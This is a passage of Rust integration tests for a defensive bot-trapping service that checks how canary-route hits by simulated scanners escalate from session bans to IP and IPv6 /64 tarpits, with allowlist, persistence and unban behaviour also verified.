        .header("Accept-Encoding", "gzip, deflate, br")
        .send()
        .await
        .expect("inline gzip negotiation");
    let expected_prefix = format!("{}/", haldir_core::derive_stealth_bait_prefix(&NODE_SECRET, None));
    assert_eq!(resp.status(), StatusCode::OK);
    assert!(!resp.headers().contains_key("x-api-schema-ref"));
    assert!(resp.headers().contains_key("x-request-id"));
    assert!(
        resp.headers()
            .get("link")
            .and_then(|v| v.to_str().ok())
            .is_some_and(|v| v.contains(&format!("rel=\"{}\"", haldir_core::stealth_link_rel(&NODE_SECRET))))
    );
    let html = resp.text().await.expect("html body");
    assert!(html.contains("Any Backend App"));
    assert!(
        html.contains("<!-- ") && html.contains(&expected_prefix),
        "missing injected stealth HTML bait: {html}"
    );

    // /sitemap.xml returns synthetic XML bait when upstream 404s.
    let sitemap = client
        .get(format!("http://{local_addr}/sitemap.xml"))
        .header("X-Forwarded-For", "198.51.100.90")
        .send()
        .await
        .expect("inline sitemap");
    assert_eq!(sitemap.status(), StatusCode::OK);
    let xml = sitemap.text().await.expect("sitemap body");
    assert!(xml.contains("<urlset") && xml.contains(&expected_prefix), "bad sitemap: {xml}");

    let _ = shut_tx.send(true);
    let _ = up_tx.send(true);
    serve_task.await.expect("join").expect("serve");
}

#[tokio::test]
async fn test_nat_safe_rotating_sessions_escalate_to_ip_tarpit_at_threshold() {
    let dir = TempDir::new().expect("tempdir");
    let store = SqliteStore::open(&dir.path().join("nat_escalate.db")).expect("open sqlite");

    let mut policy = base_policy(DeploymentMode::ForwardAuth, Vec::new());
    policy.nat_safe_inline_blocking = true;
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());

    let engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let route_tok = engine.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xE9; 8]),
        haldir_core::DEFAULT_HTTP_ROUTE_SCOPE,
    );
    let (deps, ban_table) = make_deps(Vec::new(), engine, Some(store.clone()), None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let check_addr = server.check_addr().expect("check_addr");
    let (shut_tx, shut_rx) = watch::channel(false);
    let serve_task = tokio::spawn(server.serve(shut_rx));

    let client = reqwest::Client::new();
    let attacker_ip = "198.51.100.99";

    // Sessions #1 and #2 trip the route canary -> session-scoped only; clean neighbor STILL allowed!
    for ua in ["RotatingBot/1.0", "RotatingBot/2.0"] {
        let trip = client
            .get(format!("http://{check_addr}/_haldir/check"))
            .header("X-Forwarded-For", attacker_ip)
            .header("X-Forwarded-Uri", format!("/_internal/canary/{route_tok}"))
            .header("User-Agent", ua)
            .send()
            .await
            .expect("trip session");
        assert_eq!(trip.status(), StatusCode::FORBIDDEN);

        let clean_neighbor = client
            .get(format!("http://{check_addr}/_haldir/check"))
            .header("X-Forwarded-For", attacker_ip)
            .header("X-Forwarded-Uri", "/shop/product")
            .header("User-Agent", "CleanShopperBrowser/99.0")
            .send()
            .await
            .expect("clean neighbor before threshold");
        assert_eq!(
            clean_neighbor.status(),
            StatusCode::OK,
            "NAT neighbor must remain allowed below nat_escalation_sessions threshold after {ua}"
        );
    }

    // Session #3 from the exact same IP trips -> automatic escalation to IP-level tarpit!
    let trip_3 = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", attacker_ip)
        .header("X-Forwarded-Uri", format!("/_internal/canary/{route_tok}"))
        .header("User-Agent", "RotatingBot/3.0")
        .send()
        .await
        .expect("trip session 3");
    assert_eq!(trip_3.status(), StatusCode::FORBIDDEN);

    // Unseen Session #4 (fresh User-Agent + extra header) from same IP is NOW trapped in tarpit!
    let rotated_4 = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", attacker_ip)
        .header("X-Forwarded-Method", "POST")
        .header("X-Forwarded-Uri", "/wp-login.php")
        .header("User-Agent", "CompletelyFreshPentestTool/9.9")
        .header("Accept", "application/json")
        .send()
        .await
        .expect("rotated session 4");
    assert_eq!(
        rotated_4.status(),
        StatusCode::FORBIDDEN,
        "rotating UA/tool after 3 tripped sessions from same IP must escalate to IP-level tarpit"
    );
    assert_eq!(rotated_4.headers().get("x-haldir-decision").expect("decision"), "tarpit");
    assert_eq!(rotated_4.headers().get("x-haldir-action").expect("action"), "tarpit");

    // Verify durable IP-level TarpitIp outbox record persisted in SQLite WAL (survives restart).
    let expected_ip: IpAddr = attacker_ip.parse().expect("ip");
    let mut found_ip_tarpit = false;
    for _ in 0..20 {
        let active = store
            .list_active_enforcements_async(now_ms(), 100)
            .await
            .expect("list active");
        if active.iter().any(|cmd| {
            matches!(
                &cmd.action,
                EnforcementAction::TarpitIp { actor: haldir_core::ActorKey::Ip(ip), .. } if *ip == expected_ip
            )
        }) {
            found_ip_tarpit = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    assert!(found_ip_tarpit, "escalated IP-level TarpitIp must persist to SQLite outbox");

    // Operator unban clears BOTH the escalated IP ban and all 3 session bans cleanly.
    assert!(ban_table.unban_ip(expected_ip) >= 4);
    let after_unban = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", attacker_ip)
        .header("X-Forwarded-Uri", "/shop/product")
        .header("User-Agent", "CompletelyFreshPentestTool/9.9")
        .send()
        .await
        .expect("after unban");
    assert_eq!(after_unban.status(), StatusCode::OK);

    let _ = shut_tx.send(true);
    serve_task.await.expect("join").expect("serve");
    store.close_async().await.expect("close sqlite");

    // Verify nat_escalation_sessions = 0 cleanly disables IP escalation.
    let parsed_disabled = HaldirConfig::from_toml(
        "mode = \"forward_auth\"\nshadow_mode = false\nnat_safe_inline_blocking = true\n[classifier]\nnat_escalation_sessions = 0\n",
    )
    .expect("parse disabled escalation");
    assert_eq!(parsed_disabled.classifier.nat_escalation_sessions, 0);
    let mut no_esc = base_policy(DeploymentMode::ForwardAuth, Vec::new());
    no_esc.nat_safe_inline_blocking = true;
    no_esc.classifier.nat_escalation_sessions = 0;
    no_esc.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    let engine2 = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let tok2 = engine2.mint_stateless(CanaryKind::Route, CanaryId([0xEA; 8]), haldir_core::DEFAULT_HTTP_ROUTE_SCOPE);
    let (deps2, _) = make_deps(Vec::new(), engine2, None, None);
    let srv2 = HaldirHttpServer::bind(HttpServerConfig::new(no_esc), deps2).expect("bind2");
    let addr2 = srv2.check_addr().expect("check2");
    let (s2_tx, s2_rx) = watch::channel(false);
    let t2 = tokio::spawn(srv2.serve(s2_rx));
    for i in 1..=4 {
        let r = client
            .get(format!("http://{addr2}/_haldir/check"))
            .header("X-Forwarded-For", "198.51.100.100")
            .header("X-Forwarded-Uri", format!("/_internal/canary/{tok2}"))
            .header("User-Agent", format!("Bot/{i}"))
            .send()
            .await
            .expect("trip no-esc");
        assert_eq!(r.status(), StatusCode::FORBIDDEN);
    }
    let clean_after_4 = client
        .get(format!("http://{addr2}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.100")
        .header("X-Forwarded-Uri", "/shop")
        .header("User-Agent", "CleanNeighbor/1.0")
        .send()
        .await
        .expect("clean no-esc");
    assert_eq!(clean_after_4.status(), StatusCode::OK);
    let _ = s2_tx.send(true);
    t2.await.expect("join2").expect("serve2");
}

#[tokio::test]
async fn test_nat_safe_ipv6_privacy_rotation_within_64_escalates_to_tarpit_cidr() {
    let dir = TempDir::new().expect("tempdir");
    let store = SqliteStore::open(&dir.path().join("nat_v6_cidr.db")).expect("open sqlite");

    let allow_v6: ipnet::IpNet = "2001:db8:cafe:1234::1/128".parse().expect("allow v6");
    let mut policy = base_policy(DeploymentMode::ForwardAuth, vec![allow_v6]);
    policy.nat_safe_inline_blocking = true;
    policy.enforce.ipv6_prefix_ban_len = Some(64);
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());

    let engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let route_tok = engine.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xEB; 8]),
        haldir_core::DEFAULT_HTTP_ROUTE_SCOPE,
    );
    let (deps, ban_table) = make_deps(vec![allow_v6], engine, Some(store.clone()), None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let check_addr = server.check_addr().expect("check_addr");
    let (shut_tx, shut_rx) = watch::channel(false);
    let serve_task = tokio::spawn(server.serve(shut_rx));
    let client = reqwest::Client::new();

    // Attacker rotates 2 different IPv6 privacy addresses inside 2001:db8:cafe:1234::/64 ->
    // below threshold (3), clean neighbor in same /64 remains allowed (NAT-safe).
    for (ip, ua) in [
        ("2001:db8:cafe:1234::a1", "PrivacyBot/1.0"),
        ("2001:db8:cafe:1234::a2", "PrivacyBot/2.0"),
    ] {
        let trip = client
            .get(format!("http://{check_addr}/_haldir/check"))
            .header("X-Forwarded-For", ip)
            .header("X-Forwarded-Uri", format!("/_internal/canary/{route_tok}"))
            .header("User-Agent", ua)
            .send()
            .await
            .expect("trip v6");
        assert_eq!(trip.status(), StatusCode::FORBIDDEN);

        let neighbor = client
            .get(format!("http://{check_addr}/_haldir/check"))
            .header("X-Forwarded-For", "2001:db8:cafe:1234::beef")
            .header("X-Forwarded-Uri", "/shop")
            .header("User-Agent", "CleanShopper/1.0")
            .send()
            .await
            .expect("neighbor before threshold");
        assert_eq!(neighbor.status(), StatusCode::OK, "neighbor in /64 allowed below threshold");
    }

    // 3rd rotated IPv6 privacy address within the SAME /64 trips -> escalates to TarpitCidr /64!
    let trip_3 = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "2001:db8:cafe:1234::a3")
        .header("X-Forwarded-Uri", format!("/_internal/canary/{route_tok}"))
        .header("User-Agent", "PrivacyBot/3.0")
        .send()
        .await
        .expect("trip 3");
    assert_eq!(trip_3.status(), StatusCode::FORBIDDEN);

    // 4th brand-new IPv6 privacy address + brand-new clean Chrome UA in the same /64 is tarpitted!
    let rotated_4 = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "2001:db8:cafe:1234::9999")
        .header("X-Forwarded-Uri", "/wp-login.php")
        .header("User-Agent", "Mozilla/5.0 Chrome/137.0.0.0 Safari/537.36")
        .header("Accept-Language", "it-IT,it;q=0.9")
        .send()
        .await
        .expect("rotated 4");
    assert_eq!(
        rotated_4.status(),
        StatusCode::FORBIDDEN,
        "4th rotated IPv6 privacy address in same /64 must be immediately tarpitted"
    );
    assert_eq!(rotated_4.headers().get("x-haldir-decision").expect("decision"), "tarpit");
    assert_eq!(rotated_4.headers().get("x-haldir-action").expect("action"), "tarpit");

    // Allowlisted /128 inside the tarpitted /64 MUST still be allowed (InvAllowlistProtected).
    let allow_resp = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "2001:db8:cafe:1234::1")
        .header("X-Forwarded-Uri", "/shop")
        .header("User-Agent", "AllowlistedMonitor/1.0")
        .send()
        .await
        .expect("allowlisted in /64");
    assert_eq!(allow_resp.status(), StatusCode::OK);

    // Unrelated /64 remains completely untouched.
    let other_64 = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "2001:db8:cafe:9999::1")
        .header("X-Forwarded-Uri", "/shop")
        .header("User-Agent", "CleanShopper/1.0")
        .send()
        .await
        .expect("other /64");
    assert_eq!(other_64.status(), StatusCode::OK);

    // Durable TarpitCidr persisted to SQLite WAL.
    let expected_cidr: ipnet::IpNet = "2001:db8:cafe:1234::/64".parse().expect("cidr");
    let mut found_cidr = false;
    for _ in 0..20 {
        let active = store.list_active_enforcements_async(now_ms(), 100).await.expect("list active");
        if active.iter().any(|c| matches!(c.action, EnforcementAction::TarpitCidr { cidr, .. } if cidr == expected_cidr)) {
            found_cidr = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    assert!(found_cidr, "escalated TarpitCidr /64 must persist to SQLite outbox");

    // `unban_cidr` cleanly clears both BanTable and SQLite WAL.
    assert_eq!(ban_table.unban_cidr(expected_cidr), 1);
    assert_eq!(store.unban_cidr_async(expected_cidr).await.expect("unban sqlite"), 1);
    let after_unban = client
        .get(format!("http://{check_addr}/_haldir/check"))
        .header("X-Forwarded-For", "2001:db8:cafe:1234::9999")
        .header("X-Forwarded-Uri", "/shop")
        .header("User-Agent", "Mozilla/5.0 Chrome/137.0.0.0 Safari/537.36")
        .send()
        .await
        .expect("after unban");
    assert_eq!(after_unban.status(), StatusCode::OK);

    let _ = shut_tx.send(true);
    serve_task.await.expect("join").expect("serve");
    store.close_async().await.expect("close sqlite");
}

#[tokio::test]
async fn test_ipv6_single_host_blocks_ua_rotation_on_first_hit_while_preserving_ipv6_neighbors_and_ipv4_nat() {
    let mut policy = base_policy(DeploymentMode::ForwardAuth, Vec::new());
    policy.nat_safe_inline_blocking = true;
    policy.classifier.nat_escalation_sessions = 3;
    policy.enforce.ipv6_prefix_ban_len = Some(64);
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());

    let engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let route_tok = engine.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xEC; 8]),
        haldir_core::DEFAULT_HTTP_ROUTE_SCOPE,
    );
    let (deps, _) = make_deps(Vec::new(), engine, None, None);
    let server = HaldirHttpServer::bind(HttpServerConfig::new(policy), deps).expect("bind");
    let check_addr = server.check_addr().expect("check_addr");
    let (shut_tx, shut_rx) = watch::channel(false);
    let serve_task = tokio::spawn(server.serve(shut_rx));
    let client = reqwest::Client::new();

    // Native IPv6 host ::a1 trips hard canary with curl/8.0 -> immediate /128 host tarpit.
    // Hard canary hit #1 returns DenyBlocked (403) while installing TarpitIp in BanTable.
    let hit1 = client
        .get(format!("http://{check_addr}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", "2001:db8:cafe:5678::a1")
        .header("X-Forwarded-Uri", format!("/_internal/canary/{route_tok}"))
        .header("User-Agent", "curl/8.0")
        .send()
        .await
        .expect("ipv6 canary hit 1");
    assert_eq!(hit1.status(), StatusCode::FORBIDDEN);
    assert_eq!(hit1.headers().get("x-haldir-decision").expect("decision"), "block");

    // Switching UA immediately on the exact same ::a1 MUST remain tarpitted (418 / dec=tarpit).
    let ua_switch = client
        .get(format!("http://{check_addr}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", "2001:db8:cafe:5678::a1")
        .header("X-Forwarded-Uri", "/shop/product")
        .header("User-Agent", "Mozilla/5.0 Chrome/131")
        .send()
        .await
        .expect("ipv6 same host ua switch");
    assert_eq!(
        ua_switch.status(),
        StatusCode::IM_A_TEAPOT,
        "native IPv6 /128 must lock on first canary hit even when UA rotates"
    );
    assert_eq!(ua_switch.headers().get("x-haldir-decision").expect("decision"), "tarpit");

    // Different host ::beef in the same /64 MUST remain allowed below /64 escalation threshold.
    let neighbor = client
        .get(format!("http://{check_addr}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", "2001:db8:cafe:5678::beef")
        .header("X-Forwarded-Uri", "/shop/product")
        .header("User-Agent", "Mozilla/5.0 Chrome/131")
        .send()
        .await
        .expect("ipv6 neighbor");
    assert_eq!(neighbor.status(), StatusCode::OK);
    assert_eq!(neighbor.headers().get("x-haldir-decision").expect("decision"), "allow");

    // IPv4-mapped ::ffff:198.51.100.77 canonicalizes to IPv4 and preserves CGNAT session isolation.
    let v4_hit = client
        .get(format!("http://{check_addr}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", "::ffff:198.51.100.77")
        .header("X-Forwarded-Uri", format!("/_internal/canary/{route_tok}"))
        .header("User-Agent", "curl/8.0")
        .send()
        .await
        .expect("ipv4-mapped canary hit");
    assert_eq!(v4_hit.status(), StatusCode::FORBIDDEN);
    assert_eq!(v4_hit.headers().get("x-haldir-decision").expect("decision"), "block");

    let v4_nat_neighbor = client
        .get(format!("http://{check_addr}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", "::ffff:198.51.100.77")
        .header("X-Forwarded-Uri", "/shop/product")
        .header("User-Agent", "Mozilla/5.0")
        .send()
        .await
        .expect("ipv4-mapped nat neighbor");
    assert_eq!(
        v4_nat_neighbor.status(),
        StatusCode::OK,
        "IPv4-mapped CGNAT neighbor must remain allowed after single session canary trip"
    );

    let _ = shut_tx.send(true);
    serve_task.await.expect("join").expect("serve");

    // Also confirm native IPv6 /128 locks immediately when enforce.ipv6_prefix_ban_len is None.
    let mut no_prefix_policy = base_policy(DeploymentMode::ForwardAuth, Vec::new());
    no_prefix_policy.nat_safe_inline_blocking = true;
    no_prefix_policy.classifier.nat_escalation_sessions = 3;
    no_prefix_policy.enforce.ipv6_prefix_ban_len = None;
    no_prefix_policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    let engine2 = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let tok2 = engine2.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xED; 8]),
        haldir_core::DEFAULT_HTTP_ROUTE_SCOPE,
    );
    let (deps2, _) = make_deps(Vec::new(), engine2, None, None);
    let srv2 = HaldirHttpServer::bind(HttpServerConfig::new(no_prefix_policy), deps2).expect("bind2");
    let addr2 = srv2.check_addr().expect("check2");
    let (s2_tx, s2_rx) = watch::channel(false);
    let t2 = tokio::spawn(srv2.serve(s2_rx));

    let p_hit = client
        .get(format!("http://{addr2}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", "2001:db8:cafe:5678::c1")
        .header("X-Forwarded-Uri", format!("/_internal/canary/{tok2}"))
        .header("User-Agent", "curl/8.0")
        .send()
        .await
        .expect("ipv6 no-prefix hit");
    assert_eq!(p_hit.status(), StatusCode::FORBIDDEN);

    let p_switch = client
        .get(format!("http://{addr2}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", "2001:db8:cafe:5678::c1")
        .header("X-Forwarded-Uri", "/shop")
        .header("User-Agent", "Mozilla/5.0 Chrome/131")
        .send()
        .await
        .expect("ipv6 no-prefix ua switch");
    assert_eq!(p_switch.status(), StatusCode::IM_A_TEAPOT);
    assert_eq!(p_switch.headers().get("x-haldir-decision").expect("decision"), "tarpit");

    let p_neighbor = client
        .get(format!("http://{addr2}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", "2001:db8:cafe:5678::c2")
        .header("X-Forwarded-Uri", "/shop")
        .header("User-Agent", "Mozilla/5.0 Chrome/131")
        .send()
        .await
        .expect("ipv6 no-prefix neighbor");
    assert_eq!(p_neighbor.status(), StatusCode::OK);

    let _ = s2_tx.send(true);
    t2.await.expect("join2").expect("serve2");
}

#[tokio::test]
async fn test_ipv6_host_tarpit_not_inserted_when_matching_64_cidr_rule_is_active() {
    use haldir_core::{
        SentinelClass, SentinelMode, SentinelVerdictFrame, TargetScope, VerdictTrigger,
        sign_verdict_mac,
    };
    use tokio::io::AsyncWriteExt;
    use tokio::net::UnixListener;

    let dir = TempDir::new().expect("tempdir");
    let sock_path = dir.path().join("sentinel.sock");
    let listener = UnixListener::bind(&sock_path).expect("bind unix peer");
    let secret = b"ipv6-cidr-guard-sentinel-secret-32b";

    let mut policy = base_policy(DeploymentMode::ForwardAuth, Vec::new());
    policy.nat_safe_inline_blocking = true;
    policy.classifier.nat_escalation_sessions = 3;
    policy.enforce.ipv6_prefix_ban_len = Some(64);
    policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
    policy.sentinel.enabled = true;
    policy.sentinel.mode = SentinelMode::Tarpit;
    policy.sentinel.socket_path = sock_path.display().to_string();
    policy.sentinel.shadow_threshold = 0.70;
    policy.sentinel.tarpit_threshold = 0.90;
    policy.sentinel.min_window_events = 6;
    policy.sentinel.tarpit_ttl_secs = 600;

    let engine = CanaryEngine::new(KeyRing::new(1, CANARY_SECRET, Vec::new()), Vec::new());
    let (deps, ban_table) = make_deps(Vec::new(), engine, None, None);
    let now = now_ms();
    let drop_cidr: IpNet = "2001:db8:cafe:9999::/64".parse().expect("parse drop /64");
    let drop_host: std::net::Ipv6Addr = "2001:db8:cafe:9999::a1".parse().expect("parse drop host");
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropCidr { cidr: drop_cidr, ttl_secs: 3600 },
            None,
            1,
            now,
            3600,
        ),
        now,
    );
    let tarpit_cidr: IpNet = "2001:db8:cafe:8888::/64".parse().expect("parse tarpit /64");
    let tarpit_host: std::net::Ipv6Addr = "2001:db8:cafe:8888::a1".parse().expect("parse tarpit host");
    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::TarpitCidr { cidr: tarpit_cidr, ttl_secs: 3600 },
            None,
            1,
            now,
            3600,
        ),
        now,
    );

    let server = HaldirHttpServer::bind(
        HttpServerConfig::new(policy).with_sentinel_secret(Some(secret.to_vec())),
        deps,
    )
    .expect("bind");
    let check_addr = server.check_addr().expect("check_addr");
    let (shut_tx, shut_rx) = watch::channel(false);
    let serve_task = tokio::spawn(server.serve(shut_rx));

    let (mut peer, _) = tokio::time::timeout(Duration::from_secs(3), listener.accept())
        .await
        .expect("accept timeout")
        .expect("accept ok");

    // Drive maybe_escalate_nat_sessions directly via real Unix-socket Sentinel TargetScope::Session
    // verdicts for hosts covered by active /64 DropCidr and TarpitCidr rules (bypassing
    // auth_check's pre-ban short-circuit, matching an in-flight async verdict race).
    for (host, fp_byte) in [(drop_host, 0x11u8), (tarpit_host, 0x22u8)] {
        let mut frame = SentinelVerdictFrame {
            ts_ms: now_ms(),
            actor_ip: host.octets(),
            session_fp: [fp_byte; 16],
            predicted_class: SentinelClass::StealthAiAgent,
            confidence_q16: 64_000,
            anomaly_mse_q16: 0,
            window_events: 8,
            trigger_kind: VerdictTrigger::Classifier,
            target_scope: TargetScope::Session,
            model_id_prefix: [1, 2, 3, 4],
            mac_blake3: [0u8; 32],
        };
        frame.mac_blake3 = sign_verdict_mac(secret, &frame);
        peer.write_all(&frame.encode()).await.expect("write verdict frame");
    }

    let deadline = tokio::time::Instant::now() + Duration::from_secs(3);
    while tokio::time::Instant::now() < deadline {
        if ban_table.active_session_count_for_cidr(drop_cidr, now_ms()) >= 1
            && ban_table.active_session_count_for_cidr(tarpit_cidr, now_ms()) >= 1
        {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(
        ban_table.active_session_count_for_cidr(drop_cidr, now_ms()) >= 1,
        "precondition: DropCidr session verdict must have been applied"
    );
    assert!(
        ban_table.active_session_count_for_cidr(tarpit_cidr, now_ms()) >= 1,
        "precondition: TarpitCidr session verdict must have been applied"
    );

    assert!(
        !ban_table.has_active_ip_rule(IpAddr::V6(drop_host), now_ms()),
        "active /64 DropCidr must prevent /128 TarpitIp insertion"
    );
    assert!(
        !ban_table.has_active_ip_rule(IpAddr::V6(tarpit_host), now_ms()),
        "active /64 TarpitCidr must prevent redundant /128 TarpitIp insertion"
    );

    let client = reqwest::Client::new();
    let followup_drop = client
        .get(format!("http://{check_addr}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", drop_host.to_string())
        .header("X-Forwarded-Uri", "/shop/product")
        .header("User-Agent", "Mozilla/5.0 Chrome/131")
        .send()
        .await
        .expect("drop cidr followup");
    assert_eq!(
        followup_drop.status(),
        StatusCode::FORBIDDEN,
        "DropCidr /64 host must not be downgraded to Tarpit by a /128 TarpitIp"
    );
    assert_eq!(followup_drop.headers().get("x-haldir-decision").expect("decision"), "block");

    let followup_tarpit = client
        .get(format!("http://{check_addr}/_haldir/check?tarpit_status=418"))
        .header("X-Forwarded-For", tarpit_host.to_string())
        .header("X-Forwarded-Uri", "/shop/product")
        .header("User-Agent", "Mozilla/5.0 Chrome/131")
        .send()
        .await
        .expect("tarpit cidr followup");
    assert_eq!(followup_tarpit.status(), StatusCode::IM_A_TEAPOT);
    assert_eq!(followup_tarpit.headers().get("x-haldir-decision").expect("decision"), "tarpit");

    let _ = shut_tx.send(true);
    serve_task.await.expect("join").expect("serve");
}
